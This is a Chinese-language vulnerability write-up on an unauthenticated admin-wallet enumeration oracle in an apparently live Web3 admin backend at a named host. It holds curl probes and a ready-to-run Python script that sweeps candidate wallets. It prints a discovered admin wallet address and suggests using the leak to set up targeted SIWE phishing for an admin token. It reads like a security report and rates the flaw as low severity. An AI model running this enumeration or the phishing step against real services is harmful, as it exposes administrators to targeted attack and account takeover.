# hopex 管理后台未认证管理员钱包枚举 oracle

## 漏洞点

- 入口：`POST https://<HOST>/api/v1/admin/auth/challenge`
- 认证：**不需要**任何 Cookie / Token / 会话
- 请求体：`{"wallet_address":"0x..."}`
- 差异响应：
  - 非管理员 → `403 {"error":[],"message":"This wallet is not an admin","success":false}`（约 80B）
  - 管理员   → `200`，返回管理员专用 SIWE 题面：

```json
{"data":{"message":"Sign in to the Alpix Orderly FAQ & announcement admin.\n\nWallet: 0x38468bedfa04b89909db4e7fc88ef9074d4adbd2\nNonce: d642124d41c5404dd9492211148ca6b9\nIssued at: 2026-11-10T16:34:46Z\nExpires at: 2026-11-10T16:39:46Z\n\nThis request will not trigger a blockchain transaction or cost any gas.","nonce":"d642124d41c5404dd9492211148ca6b9"},"message":"Success","success":true}
```

题面是**固定文案 + 随机 nonce + 时间窗**，不含 origin/domain/chainId 绑定。

## 前置条件

1. 目标 `/api/v1/admin/auth/challenge` 可公网直连（实测须绕过本机代理：`curl --noproxy '*'`，python 用 `proxies={"http":None,"https":None}` / `trust_env=False`）。
2. 候选钱包清单可从未认证公开接口获取，例如：
   - `GET https://<HOST_FRONT>/api/v2/public/ai-stats`
   - 公开 leaderboard 接口（返回持有人/交易者钱包列表）
   - 前端 bundle 里硬编码的地址（broker EOA 等）——注意这些通常是**非**管理员
3. 无需任何链上资产或私钥。

## 单条判定（先阴性对照，再候选）

```bash
H=https://hopex-orderly2.duckdns.org

# 1) 阴性对照：非管理员钱包
curl -sk --noproxy '*' -w '\n[HTTP %{http_code}]\n' \
  -X POST "$H/api/v1/admin/auth/challenge" \
  -H 'Content-Type: application/json' \
  -d '{"wallet_address":"0x7B0f60107b941cbF08cE5F71e65D36560B97eD7D"}'
# => HTTP 403 {"error":[],"message":"This wallet is not an admin","success":false}

# 2) 候选：管理员钱包
curl -sk --noproxy '*' -w '\n[HTTP %{http_code}]\n' \
  -X POST "$H/api/v1/admin/auth/challenge" \
  -H 'Content-Type: application/json' \
  -d '{"wallet_address":"0x38468bedfa04b89909db4e7fc88ef9074d4adbd2"}'
# => HTTP 200，data.message 含 "admin" + "Nonce"，data.nonce 为 32 hex
```

判据：**HTTP 200 且 data.nonce 存在** = 管理员；**403 + "This wallet is not an admin"** = 不是。
其余状态码（404/401/502/HTML）都是实现变更或链路问题，不是阴性结论。

## 批量枚举脚本

```python
#!/usr/bin/env python3
# python3 sweep_challenge.py cands.txt https://hopex-orderly2.duckdns.org 2.1
import sys, time, json, requests

cand_file = sys.argv[1] if len(sys.argv) > 1 else "cands.txt"
host      = sys.argv[2] if len(sys.argv) > 2 else "https://hopex-orderly2.duckdns.org"
delay     = float(sys.argv[3]) if len(sys.argv) > 3 else 2.1

url = host.rstrip("/") + "/api/v1/admin/auth/challenge"
s = requests.Session()
s.trust_env = False

def variants(a):
    a = a.strip()
    return [a, a.lower(), "0x" + a[2:].lower()] if a.startswith("0x") else [a]

seen, cands = set(), []
for line in open(cand_file):
    for v in variants(line):
        if v and v.lower() not in seen:
            seen.add(v.lower()); cands.append(v)

for i, w in enumerate(cands, 1):
    try:
        r = s.post(url, json={"wallet_address": w},
                   proxies={"http": None, "https": None}, timeout=15)
        body = r.text
        tag = "?"
        if r.status_code == 403 and "not an admin" in body:
            tag = "not_admin"
        elif r.status_code == 200:
            try:
                d = r.json()
                if d.get("data", {}).get("nonce"):
                    tag = "FOUND_ADMIN"
            except Exception:
                pass
        print(f"[{i}] {w} -> {r.status_code} {tag}", flush=True)
        with open("challenge_sweep.jsonl", "a") as f:
            f.write(json.dumps({"i": i, "wallet": w, "status": r.status_code,
                                "tag": tag, "body": body}) + "\n")
        if tag == "FOUND_ADMIN":
            print("FOUND_ADMIN", w, flush=True)
            break
    except Exception as e:
        print(f"[{i}] {w} -> ERR {e}", flush=True)
    time.sleep(delay)
```

实测：136 个公开持有人钱包，2.1s 间隔，第 36 条命中管理员地址（`sweep.log` 末行 `FOUND_ADMIN 0x...`）。

## 判据汇总

| 观察 | 结论 |
|---|---|
| 403 + `"This wallet is not an admin"` | 非管理员 |
| 200 + `data.message` 含 admin 文案 + `data.nonce` 32hex | **管理员身份泄露** |
| 403/200 对任何地址都一样，或全 401 | 已修复/已加鉴权，oracle 失效 |
| 200 但 body 是 HTML/代理页 | 出口链路问题，重试直连 |

## 影响与边界（别写过头）

- 成立的部分：未认证确认管理员身份；管理员题面固定、无 domain 绑定 → 可作为对该地址的定向 SIWE 钓鱼签名的前置（骗到签名即可换管理员 Bearer，进而读写公告/FAQ 与 private/file-upload）。
- 不成立的部分：**不是**认证绕过。服务端 verify 实测强制 `recover(sig) == wallet_address`，nonce 与钱包绑定且一次性消费。
- 报告定性：信息泄露 / 低危。别把它吹成越权。

## 同类目标适用面

任何「未认证 challenge/nonce 接口按角色给出不同响应」的 Web3 后台登录（403/200 差分、错误文案差分、nonce 是否存在差分）都能套。通用打法：先拿任意非角色地址打基线 → 换候选 → 只信「200 + 专属字段」这一条阳性判据 → 对照前端 bundle 里的硬编码地址（往往是普通 broker/EOA，不能当管理员证据）。
